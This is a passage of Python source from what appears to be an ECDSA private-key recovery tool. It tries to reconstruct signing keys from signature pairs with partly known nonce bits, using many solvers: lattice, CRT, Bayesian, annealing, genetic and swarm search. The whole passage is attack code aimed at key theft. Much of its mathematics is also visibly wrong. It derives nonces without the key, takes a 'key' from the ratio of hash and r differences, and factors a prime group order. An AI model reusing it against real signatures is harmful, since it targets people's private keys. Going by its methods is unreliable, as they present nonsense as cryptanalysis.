                            d_cand = d_cand % N
                            if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return d_cand
                elif strategy_name == 'CoppersmithSolver':
                    for kv in [known_val, (-known_val) % N]:
                        s1, s2 = cluster
                        result = CoppersmithSolver.solve_ecdsa_coppersmith(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv)
                        if result:
                            for d_cand in result:
                                d_cand = d_cand % N
                                if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                    return d_cand
                elif strategy_name == 'CRISPPSolver':
                    for kv in [known_val, (-known_val) % N]:
                        s1, s2 = cluster
                        result = CRISPPSolver.crissp_search(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv, max_iterations=2000000, confidence_level=0.99)
                        if result:
                            d_cand = result % N
                            if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return d_cand
                elif strategy_name == 'BayesianInferenceEngine':
                    for kv in [known_val, (-known_val) % N]:
                        bayesian = BayesianInferenceEngine(N)
                        if len(cluster) >= 2:
                            likelihood_func = bayesian.likelihood_from_signature(cluster[0], kv, mask)
                            bayesian.add_observation(likelihood_func)
                            likelihood_func2 = bayesian.likelihood_from_signature(cluster[1], kv, mask)
                            bayesian.add_observation(likelihood_func2)
                            top_candidates = bayesian.get_top_candidates(n=200)
                            for d_idx, prob in top_candidates:
                                d_cand = d_idx % N
                                if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                    return d_cand
                                for offset in range(1, 100000):
                                    if solver.verifier.check_key((d_cand + offset) % N, sig=cluster[0], full_k=None):
                                        return (d_cand + offset) % N
                                    if solver.verifier.check_key((d_cand - offset) % N, sig=cluster[0], full_k=None):
                                        return (d_cand - offset) % N
                elif strategy_name == 'LearningAugmentedSearch':
                    for kv in [known_val, (-known_val) % N]:
                        result = LearningAugmentedSearch.learning_augmented_solve(solver, cluster, mask, kv)
                        if result:
                            return result
                elif strategy_name == 'MultiSignatureFusionEngine':
                    for kv in [known_val, (-known_val) % N]:
                        result = MultiSignatureFusionEngine.solve_multi_signature(solver, cluster, mask, kv)
                        if result:
                            return result
                elif strategy_name == 'AdaptiveStrategyPipeline':
                    for kv in [known_val, (-known_val) % N]:
                        known_bits = bin(mask).count('1')
                        analysis = AdaptiveStrategyPipeline.analyze_problem(cluster, mask, known_bits)
                        result = AdaptiveStrategyPipeline.execute_pipeline(solver, cluster, mask, kv, analysis)
                        if result:
                            return result
                elif strategy_name == 'ExtendedSearchEngine':
                    for kv in [known_val, (-known_val) % N]:
                        if len(cluster) >= 2:
                            s1, s2 = cluster
                            result = ExtendedSearchEngine.parallel_gradient_descent(
                                s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv,
                                solver.verifier, cluster, num_workers=max(1, cpu_count() // 2),
                                iterations_per_worker=100000
                            )
                            if result:
                                return result
            except Exception:
                continue
        return None

class FallbackSolverEngine:
    @staticmethod
    def exhaustive_fallback(solver, cluster, mask, known_val):
        import time
        start = time.time()
        s1, s2 = cluster
        delta_z = (s1.z - s2.z) % N
        delta_r = (s1.r - s2.r) % N
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N)
        center = (delta_z * inv_delta_r) % N
        for radius in [1000, 10000, 100000, 1000000, 10000000]:
            for step in [1, 10, 100, 1000]:
                for offset in range(0, radius, step):
                    for direction in [1, -1]:
                        test = (center + direction * offset) % N
                        if solver.verifier.check_key(test, sig=cluster[0], full_k=None):
                            return test
            if time.time() - start > 60:
                break
        return None

    @staticmethod
    def lattice_fallback(solver, cluster, mask, known_val):
        s1, s2 = cluster
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        for dim in [50, 100, 150, 200]:
            try:
                M = AdvancedLatticeConstructor.build_ntru_ecdsa_lattice(
                    s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound
                )
                M = LatticePreconditioner.full_precondition(M, dim, bound)
                M = AdaptiveLatticeReductionEngine.adaptive_block_growth(M, dim)
                M = AdaptiveLatticeReductionEngine.iterative_deep_refinement(M, dim)
                for i in range(min(dim, 50)):
                    for j in range(min(dim, 25)):
                        d_cand = abs(int(M[i, j])) % N
                        if 0 < d_cand < N:
                            if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return d_cand
            except Exception:
                continue
        return None

    @staticmethod
    def all_methods_fallback(solver, cluster, mask, known_val):
        methods = [
            FallbackSolverEngine.exhaustive_fallback,
            FallbackSolverEngine.lattice_fallback,
        ]
        for method in methods:
            for kv in [known_val, (-known_val) % N]:
                try:
                    result = method(solver, cluster, mask, kv)
                    if result:
                        return result
                except Exception:
                    continue
        return None

class SpecializedLatticeSolvers:
    @staticmethod
    def solve_lsb_leakage(solver, cluster, mask, known_val):
        if len(cluster) < 2:
            return None
        s1, s2 = cluster
        known_bits = bin(mask).count('1')
        if known_bits < 32:
            return None
        inv_s1 = pow(s1.s, -1, N)
        inv_s2 = pow(s2.s, -1, N)
        k1_known = known_val
        k2_known = known_val
        d_from_k1 = ((s1.s * k1_known - s1.z) * pow(s1.r, -1, N)) % N
        d_from_k2 = ((s2.s * k2_known - s2.z) * pow(s2.r, -1, N)) % N
        candidates = [d_from_k1, d_from_k2]
        for d in candidates:
            if solver.verifier.check_key(d, sig=cluster[0], full_k=None):
                return d
        for offset in range(1, 1000000):
            for d in candidates:
                test_d = (d + offset) % N
                if solver.verifier.check_key(test_d, sig=cluster[0], full_k=None):
                    return test_d
                test_d = (d - offset) % N
                if solver.verifier.check_key(test_d, sig=cluster[0], full_k=None):
                    return test_d
        return None

    @staticmethod
    def solve_msb_leakage(solver, cluster, mask, known_val):
        if len(cluster) < 2:
            return None
        known_bits = bin(mask).count('1')
        if known_bits < 64:
            return None
        return SpecializedLatticeSolvers.solve_lsb_leakage(solver, cluster, mask, known_val)

    @staticmethod
    def solve_mixed_leakage(solver, cluster, mask, known_val):
        if len(cluster) < 2:
            return None
        gaps = solver.extract_bit_gaps(mask)
        if not gaps:
            return None
        sorted_gaps = sorted(gaps, key=lambda g: g['length'], reverse=True)
        for gap in sorted_gaps[:10]:
            gap_mask = ((1 << gap['length']) - 1) << gap['shift']
            adjusted_mask = mask | gap_mask
            adjusted_val = known_val
            for offset in range(1 << gap['length']):
                candidate_val = known_val | (offset << gap['shift'])
                result = solver.SpectreKey(cluster, adjusted_mask, candidate_val)
                if result:
                    return result
        return None

    @staticmethod
    def solve_with_bit_guessing(solver, cluster, mask, known_val, num_bits=8):
        if len(cluster) < 2:
            return None
        unknown_positions = [i for i in range(256) if not ((mask >> i) & 1)]
        if len(unknown_positions) < num_bits:
            return None
        positions_to_guess = unknown_positions[:num_bits]
        for guess in range(1 << num_bits):
            adjusted_mask = mask
            adjusted_val = known_val
            for i, pos in enumerate(positions_to_guess):
                bit = (guess >> i) & 1
                adjusted_mask |= (1 << pos)
                if bit:
                    adjusted_val |= (1 << pos)
            result = solver.SpectreKey(cluster, adjusted_mask, adjusted_val)
            if result:
                return result
            for kv in [adjusted_val, (-adjusted_val) % N]:
                result = StrategyFusionEngine.ensemble_solve(solver, cluster, adjusted_mask, kv)
                if result:
                    return result
        return None

    @staticmethod
    def solve_distributed_leakage(solver, cluster, mask, known_val):
        if len(cluster) < 2:
            return None
        known_bits = bin(mask).count('1')
        if known_bits < 100:
            return None
        inv_s1 = pow(cluster[0].s, -1, N)
        inv_s2 = pow(cluster[1].s, -1, N)
        r1, s1v, z1 = cluster[0].r, cluster[0].s, cluster[0].z
        r2, s2v, z2 = cluster[1].r, cluster[1].s, cluster[1].z
        u1 = (r1 * inv_s1) % N
        t1 = (z1 * inv_s1) % N
        u2 = (r2 * inv_s2) % N
        t2 = (z2 * inv_s2) % N
        segments = solver.extract_bit_gaps(mask)
        for seg in segments:
            pos = seg['shift']
            length = seg['length']
            seg_mask = ((1 << length) - 1) << pos
            for trial in range(min(1 << min(length, 16), 65536)):
                trial_val = known_val | (trial << pos)
                k1_trial = trial_val
                k2_trial = trial_val
                d1 = ((s1v * k1_trial - z1) * pow(r1, -1, N)) % N
                d2 = ((s2v * k2_trial - z2) * pow(r2, -1, N)) % N
                if d1 == d2 and solver.verifier.check_key(d1, sig=cluster[0], full_k=None):
                    return d1
        return None

class AdvancedSignatureAnalyzer:
    @staticmethod
    def detect_nonce_pattern(signatures, N_val):
        patterns = {}
        for i, sig in enumerate(signatures):
            try:
                inv_s = pow(sig.s, -1, N_val)
                k = (sig.z * inv_s) % N_val
                k_bin = bin(k)[2:].zfill(256)
                patterns[i] = {
                    'leading_zeros': len(k_bin) - len(k_bin.lstrip('0')),
                    'trailing_zeros': len(k_bin) - len(k_bin.rstrip('0')),
                    'alternating_score': sum(1 for j in range(1, len(k_bin)) if k_bin[j] != k_bin[j-1]),
                    'run_length_max': max(len(run) for run in k_bin.split('0') + k_bin.split('1') if run),
                    'bit_balance': k_bin.count('1'),
                }
            except Exception:
                patterns[i] = None
        return patterns

    @staticmethod
    def detect_correlated_signatures(signatures, N_val, threshold=0.1):
        correlated_pairs = []
        n = len(signatures)
        for i in range(n):
            for j in range(i+1, n):
                try:
                    inv_s1 = pow(signatures[i].s, -1, N_val)
                    inv_s2 = pow(signatures[j].s, -1, N_val)
                    k1 = (signatures[i].z * inv_s1) % N_val
                    k2 = (signatures[j].z * inv_s2) % N_val
                    diff = (k1 - k2) % N_val
                    normalized_diff = diff / N_val
                    if abs(normalized_diff) < threshold or abs(1 - normalized_diff) < threshold:
                        correlated_pairs.append((i, j, diff))
                except Exception:
                    continue
        return correlated_pairs

    @staticmethod
    def estimate_leakage_quality(signatures, mask, known_val, N_val):
        if not signatures:
            return 0.0
        total_score = 0
        for sig in signatures:
            try:
                inv_s = pow(sig.s, -1, N_val)
                k = (sig.z * inv_s) % N_val
                match = 256 - bin((k & mask) ^ known_val).count('1')
                total_score += match / 256.0
            except Exception:
                continue
        return total_score / max(len(signatures), 1)

    @staticmethod
    def find_best_signature_pair(signatures, mask, known_val, N_val):
        if len(signatures) < 2:
            return None
        best_pair = None
        best_score = -1
        for i in range(len(signatures)):
            for j in range(i+1, len(signatures)):
                try:
                    inv_s1 = pow(signatures[i].s, -1, N_val)
                    inv_s2 = pow(signatures[j].s, -1, N_val)
                    k1 = (signatures[i].z * inv_s1) % N_val
                    k2 = (signatures[j].z * inv_s2) % N_val
                    match1 = 256 - bin((k1 & mask) ^ known_val).count('1')
                    match2 = 256 - bin((k2 & mask) ^ known_val).count('1')
                    score = match1 + match2
                    if score > best_score:
                        best_score = score
                        best_pair = (i, j)
                except Exception:
                    continue
        return best_pair

class LatticeDimensionOptimizer:
    @staticmethod
    def optimal_dimension(known_bits, num_signatures, strategy='default'):
        import math
        unknown_bits = 256 - known_bits
        if strategy == 'conservative':
            base = known_bits // 2 + 10
        elif strategy == 'aggressive':
            base = known_bits + 20
        elif strategy == 'minimal':
            base = max(20, known_bits // 3)
        else:
            base = known_bits // 2 + 20
        sig_bonus = min(num_signatures * 5, 50)
        dim = base + sig_bonus
        dim = max(20, min(dim, 246))
        return dim

    @staticmethod
    def dimension_schedule(known_bits, num_signatures):
        import math
        dims = []
        base = LatticeDimensionOptimizer.optimal_dimension(known_bits, num_signatures, 'minimal')
        dim = base
        while dim <= 246:
            dims.append(dim)
            if dim < 50:
                dim += 10
            elif dim < 100:
                dim += 15
            elif dim < 150:
                dim += 20
            else:
                dim += 25
        dims = [d for d in dims if d <= 246]
        if not dims or dims[-1] < 246:
            dims.append(246)
        return dims

    @staticmethod
    def block_size_schedule(dim, unknown_bits):
        import math
        if unknown_bits < 32:
            return [min(20, dim), min(40, dim), min(60, dim)]
        elif unknown_bits < 64:
            return [min(30, dim), min(50, dim), min(80, dim)]
        elif unknown_bits < 100:
            return [min(40, dim), min(60, dim), min(100, dim)]
        else:
            return [min(50, dim), min(80, dim), min(120, dim)]

class ExtendedSearchEngineV2:
    @staticmethod
    def simulated_annealing_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, iterations=100000):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        current = center
        best = center
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def score_func(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        best_score = score_func(best)
        temp = 1000000.0
        cooling = 0.99995
        for _ in range(iterations):
            if temp < 0.1:
                step = random.choice([-1, 1])
            else:
                step = int(random.gauss(0, temp))
            neighbor = (current + step) % N_val
            current_score = score_func(current)
            neighbor_score = score_func(neighbor)
            delta = neighbor_score - current_score
            if delta < 0 or random.random() < math.exp(-delta / max(temp, 0.001)):
                current = neighbor
                if neighbor_score < best_score:
                    best = neighbor
                    best_score = neighbor_score
                    if best_score == 0:
                        if verifier.check_key(best, sig=cluster[0], full_k=None):
                            return best
            temp *= cooling
        if best_score < 10:
            if verifier.check_key(best, sig=cluster[0], full_k=None):
                return best
        return None

    @staticmethod
    def genetic_algorithm_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, generations=100, population_size=200):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def fitness(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return 512 - (bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1'))
        population = [(center + random.randint(-1000000, 1000000)) % N_val for _ in range(population_size)]
        for _ in range(generations):
            scored = [(d, fitness(d)) for d in population]
            scored.sort(key=lambda x: -x[1])
            if scored[0][1] >= 510:
                if verifier.check_key(scored[0][0], sig=cluster[0], full_k=None):
                    return scored[0][0]
            survivors = [d for d, _ in scored[:population_size // 2]]
            new_pop = survivors[:]
            while len(new_pop) < population_size:
                p1, p2 = random.sample(survivors, 2)
                child = (p1 + p2) // 2
                if random.random() < 0.1:
                    child = (child + random.randint(-100000, 100000)) % N_val
                new_pop.append(child)
            population = new_pop
        best = max(population, key=fitness)
        if fitness(best) > 500:
            if verifier.check_key(best, sig=cluster[0], full_k=None):
                return best
        return None

    @staticmethod
    def particle_swarm_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, iterations=5000, num_particles=100):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def fitness(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return 512 - (bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1'))
        particles = [{'pos': (center + random.randint(-10000000, 10000000)) % N_val,
                      'vel': random.randint(-100000, 100000),
                      'best': None, 'best_score': -1} for _ in range(num_particles)]
        global_best = None
        global_best_score = -1
        for _ in range(iterations):
            for p in particles:
                score = fitness(p['pos'])
                if score > p['best_score']:
                    p['best_score'] = score
                    p['best'] = p['pos']
                if score > global_best_score:
                    global_best_score = score
                    global_best = p['pos']
            if global_best_score >= 510:
                if verifier.check_key(global_best, sig=cluster[0], full_k=None):
                    return global_best
            for p in particles:
                w = 0.7
                c1 = 1.5
                c2 = 1.5
                p['vel'] = int(w * p['vel'] + c1 * random.random() * (p['best'] - p['pos']) + c2 * random.random() * (global_best - p['pos']))
                p['pos'] = (p['pos'] + p['vel']) % N_val
        if global_best and global_best_score > 500:
            if verifier.check_key(global_best, sig=cluster[0], full_k=None):
                return global_best
        return None

    @staticmethod
    def hill_climbing_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, max_steps=50000):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        current = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def fitness(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        current_score = fitness(current)
        for step_size in [100000000, 10000000, 1000000, 100000, 10000, 1000, 100, 10, 1]:
            improved = True
            while improved:
                improved = False
                for direction in [-1, 1]:
                    neighbor = (current + direction * step_size) % N_val
                    score = fitness(neighbor)
                    if score < current_score:
                        current = neighbor
                        current_score = score
                        improved = True
                        if current_score == 0:
                            if verifier.check_key(current, sig=cluster[0], full_k=None):
                                return current
        if current_score < 10:
            if verifier.check_key(current, sig=cluster[0], full_k=None):
                return current
        return None

    @staticmethod
    def tabu_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, max_iter=20000, tabu_size=1000):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        current = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def fitness(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        best = current
        best_score = fitness(best)
        tabu_list = set()
        for _ in range(max_iter):
            neighbors = []
            for _ in range(50):
                step = random.randint(-100000, 100000)
                n = (current + step) % N_val
                if n not in tabu_list:
                    neighbors.append(n)
            if not neighbors:
                break
            current = min(neighbors, key=fitness)
            score = fitness(current)
            if score < best_score:
                best = current
                best_score = score
            tabu_list.add(current)
            if len(tabu_list) > tabu_size:
                tabu_list.pop()
            if best_score == 0:
                if verifier.check_key(best, sig=cluster[0], full_k=None):
                    return best
        if best_score < 10:
            if verifier.check_key(best, sig=cluster[0], full_k=None):
                return best
        return None

class NumberTheoreticTransformEngine:
    @staticmethod
    def ntt_modular_reduction(coeffs, prime, root):
        n = len(coeffs)
        if n == 0:
            return []
        result = [0] * n
        for i in range(n):
            val = 0
            pow_root = 1
            for j in range(n):
                val = (val + coeffs[j] * pow_root) % prime
                pow_root = (pow_root * pow(root, i, prime)) % prime
            result[i] = val
        return result

    @staticmethod
    def convolution_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return []
        n = 16
        coeffs_r = [(delta_r * pow(i+1, 1, N_val)) % N_val for i in range(n)]
        coeffs_z = [(delta_z * pow(i+1, 1, N_val)) % N_val for i in range(n)]
        primes = [167772161, 469762049, 1224736769]
        all_candidates = set()
        for prime in primes:
            if prime > N_val:
                continue
            root = NumberTheoreticTransformEngine._find_primitive_root(n, prime)
            if root == 0:
                continue
            ntt_r = NumberTheoreticTransformEngine.ntt_modular_reduction(coeffs_r, prime, root)
            ntt_z = NumberTheoreticTransformEngine.ntt_modular_reduction(coeffs_z, prime, root)
            conv = [(ntt_r[i] * ntt_z[i]) % prime for i in range(n)]
            for val in conv:
                d_cand = val % N_val
                if 0 < d_cand < N_val:
                    all_candidates.add(d_cand)
        return list(all_candidates)

    @staticmethod
    def _find_primitive_root(n, prime):
        for candidate in range(2, min(prime, 1000)):
            if pow(candidate, n, prime) == 1:
                is_primitive = True
                for d in range(1, n):
                    if n % d == 0 and d < n:
                        if pow(candidate, d, prime) == 1:
                            is_primitive = False
                            break
                if is_primitive:
                    return candidate
        return 0

class CRTSolverEngine:
    @staticmethod
    def crt_solve_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        moduli = [2**16, 2**20, 2**24, 2**28, 3**10, 5**8, 7**6, 11**5, 13**5, 17**4, 19**4, 23**4, 29**3, 31**3, 37**3, 41**3, 43**3, 47**3]
        residues = []
        for m in moduli:
            try:
                inv_dr = pow(delta_r, -1, m)
                residue = (delta_z * inv_dr) % m
                residues.append((residue, m))
            except Exception:
                continue
        if len(residues) < 2:
            return None
        combined = residues[0][0]
        combined_mod = residues[0][1]
        for residue, mod in residues[1:]:
            try:
                inv_combined = pow(combined_mod, -1, mod)
                k = ((residue - combined) * inv_combined) % mod
                combined = combined + combined_mod * k
                combined_mod *= mod
                combined %= combined_mod
            except Exception:
                continue
        candidates = [combined % N_val]
        for offset in range(1, 10000):
            candidates.append((combined + offset * combined_mod) % N_val)
            candidates.append((combined - offset * combined_mod) % N_val)
        return candidates

    @staticmethod
    def crt_with_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        residues = CRTSolverEngine.crt_solve_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val)
        if not residues:
            return None
        dim = min(len(residues) + 1, 50)
        bound = 2 ** (256 - bin(mask).count('1'))
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        M[0, 0] = int(N_val * scale)
        for i in range(1, min(len(residues) + 1, dim)):
            M[i, 0] = int(residues[i-1] * scale)
            M[i, i] = int(bound)
            if i < dim - 1:
                M[i, i+1] = int(scale)
        LLL.reduction(M)
        for i in range(min(dim, 20)):
            for j in range(min(dim, 10)):
                d_cand = abs(int(M[i, j])) % N_val
                if 0 < d_cand < N_val:
                    return d_cand
        return None

class PolynomialSystemSolver:
    @staticmethod
    def groebner_style_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d0 = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = [d0]
        for offset in [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 32, 64, 128, 256, 512, 1024, 2048, 4096, 8192, 16384, 32768, 65536, 131072, 262144, 524288, 1048576, 2097152, 4194304, 8388608, 16777216, 33554432, 67108864, 134217728, 268435456, 536870912, 1073741824, 2147483648]:
            candidates.append((d0 + offset) % N_val)
            candidates.append((d0 - offset) % N_val)
        for i in range(1, 50):
            candidates.append((d0 * i) % N_val)
            candidates.append((d0 * pow(i, -1, N_val)) % N_val)
        for a in range(-100, 101):
            for b in range(-100, 101):
                if a != 0 or b != 0:
                    candidates.append((d0 + a * delta_r + b * delta_z) % N_val)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def resultant_style_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = []
        for n1 in range(1, 20):
            for n2 in range(1, 20):
                try:
                    inv_n2 = pow(n2, -1, N_val)
                    d = ((d_approx * n1 + delta_z * n2) * inv_n2) % N_val
                    if 0 < d < N_val:
                        candidates.append(d)
                except Exception:
                    continue
        return list(set(candidates))

class SubfieldAnalysisEngine:
    @staticmethod
    def subfield_decomposition_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = []
        for divisor in [3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47, 53, 59, 61, 67, 71, 73, 79, 83, 89, 97, 101, 103, 107, 109, 113, 127, 131, 137, 139, 149, 151, 157, 163, 167, 173, 179, 181, 191, 193, 197, 199]:
            if N_val % divisor == 0:
                try:
                    sub_d = d_approx % divisor
                    inv_sub = pow(sub_d, -1, divisor)
                    reconstructed = (sub_d * (N_val // divisor)) % N_val
                    if 0 < reconstructed < N_val:
                        candidates.append(reconstructed)
                        candidates.append(inv_sub)
                except Exception:
                    continue
        return list(set(c for c in candidates if 0 < c < N_val)) if candidates else None

class FeatureBasedLearningAugmentedSearch:
    @staticmethod
    def extract_features(signatures, mask, known_val, N_val):
        if len(signatures) < 2:
            return None
        s1, s2 = signatures[0], signatures[1]
        delta_z = (s1.z - s2.z) % N_val
        delta_r = (s1.r - s2.r) % N_val
        delta_s = (s1.s - s2.s) % N_val
        features = {
            'delta_z_norm': delta_z // N_val if N_val > 0 else 0,
            'delta_r_norm': delta_r // N_val if N_val > 0 else 0,
            'delta_s_norm': delta_s // N_val if N_val > 0 else 0,
            'ratio_z_r': (delta_z * pow(delta_r, -1, N_val)) % N_val if delta_r != 0 else 0,
            'known_bits': bin(mask).count('1'),
            'unknown_bits': 256 - bin(mask).count('1'),
            'mask_density': bin(mask).count('1') / 256.0,
            'leading_zeros': 0,
            'trailing_zeros': 0,
            'max_gap': 0,
        }
        mask_str = bin(mask)[2:].zfill(256)
        features['leading_zeros'] = len(mask_str) - len(mask_str.lstrip('0'))
        features['trailing_zeros'] = len(mask_str) - len(mask_str.rstrip('0'))
        max_gap = 0
        current_gap = 0
        for c in mask_str:
            if c == '0':
                current_gap += 1
                max_gap = max(max_gap, current_gap)
            else:
                current_gap = 0
        features['max_gap'] = max_gap
        return features

    @staticmethod
    def learning_augmented_solve(solver, cluster, mask, known_val):
        import math, random
        features = FeatureBasedLearningAugmentedSearch.extract_features(cluster, mask, known_val, N)
        if not features:
            return None
        d_approx = features['ratio_z_r']
        known_bits = features['known_bits']
        if known_bits > 200:
            search_range = N // 10000
        elif known_bits > 150:
            search_range = N // 1000
        elif known_bits > 100:
            search_range = N // 100
        else:
            search_range = N // 10
        step = max(1, search_range // 10000)
        best_d = None
        best_score = 999999
        s1, s2 = cluster
        inv_s1 = pow(s1.s, -1, N)
        inv_s2 = pow(s2.s, -1, N)
        for offset in range(0, search_range, step):
            for direction in [1, -1]:
                test = (d_approx + direction * offset) % N
                k1 = (s1.z * inv_s1 + test * s1.r * inv_s1) % N
                k2 = (s2.z * inv_s2 + test * s2.r * inv_s2) % N
                score = bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
                if score < best_score:
                    best_score = score
                    best_d = test
                if score == 0:
                    if solver.verifier.check_key(test, sig=cluster[0], full_k=None):
                        return test
        if best_score < 10:
            if solver.verifier.check_key(best_d, sig=cluster[0], full_k=None):
                return best_d
        for fine_offset in range(1, max(step, 2)):
            for direction in [1, -1]:
                test = (best_d + direction * fine_offset) % N
                if solver.verifier.check_key(test, sig=cluster[0], full_k=None):
                    return test
        return None

    @staticmethod
    def adaptive_learning_solve(solver, cluster, mask, known_val):
        import random
        features = FeatureBasedLearningAugmentedSearch.extract_features(cluster, mask, known_val, N)
        if not features:
            return None
        d_approx = features['ratio_z_r']
        known_bits = features['known_bits']
        if known_bits > 220:
            max_radius = N // 100000
        elif known_bits > 180:
            max_radius = N // 10000
        elif known_bits > 140:
            max_radius = N // 1000
        elif known_bits > 100:
            max_radius = N // 100
        else:
            max_radius = N // 10
        s1, s2 = cluster
        inv_s1 = pow(s1.s, -1, N)
        inv_s2 = pow(s2.s, -1, N)
        def objective(d):
            k1 = (s1.z * inv_s1 + d * s1.r * inv_s1) % N
            k2 = (s2.z * inv_s2 + d * s2.r * inv_s2) % N
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        best = d_approx
        best_score = objective(best)
        temperature = max_radius / 10.0
        cooling = 0.999
        for _ in range(50000):
            step = int(random.gauss(0, temperature))
            neighbor = (best + step) % N
            score = objective(neighbor)
            if score < best_score or random.random() < 0.01:
                best = neighbor
                best_score = score
                if best_score == 0:
                    if solver.verifier.check_key(best, sig=cluster[0], full_k=None):
                        return best
            temperature *= cooling
        if best_score < 5:
            if solver.verifier.check_key(best, sig=cluster[0], full_k=None):
                return best
        return None

class CrossSignatureFusionEngine:
    @staticmethod
    def cross_signature_consistency(signatures, mask, known_val, N_val):
        if len(signatures) < 2:
            return None
        candidates_per_pair = {}
        for i in range(len(signatures)):
            for j in range(i+1, len(signatures)):
                pair_key = (i, j)
                s1, s2 = signatures[i], signatures[j]
                delta_z = (s1.z - s2.z) % N_val
                delta_r = (s1.r - s2.r) % N_val
                if delta_r == 0:
                    continue
                try:
                    d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
                    candidates_per_pair[pair_key] = [d_approx]
                    for offset in [1, 2, 4, 8, 16, 32, 64, 128, 256, 512, 1024, 2048, 4096, 8192, 16384, 32768, 65536]:
                        candidates_per_pair[pair_key].append((d_approx + offset) % N_val)
                        candidates_per_pair[pair_key].append((d_approx - offset) % N_val)
                except Exception:
                    continue
        if not candidates_per_pair:
            return None
        vote_count = {}
        for pair_key, candidates in candidates_per_pair.items():
            for d in candidates:
                d_rounded = d
                vote_count[d_rounded] = vote_count.get(d_rounded, 0) + 1
        if not vote_count:
            return None
        best_d = max(vote_count, key=vote_count.get)
        return best_d if vote_count[best_d] >= 2 else None

    @staticmethod
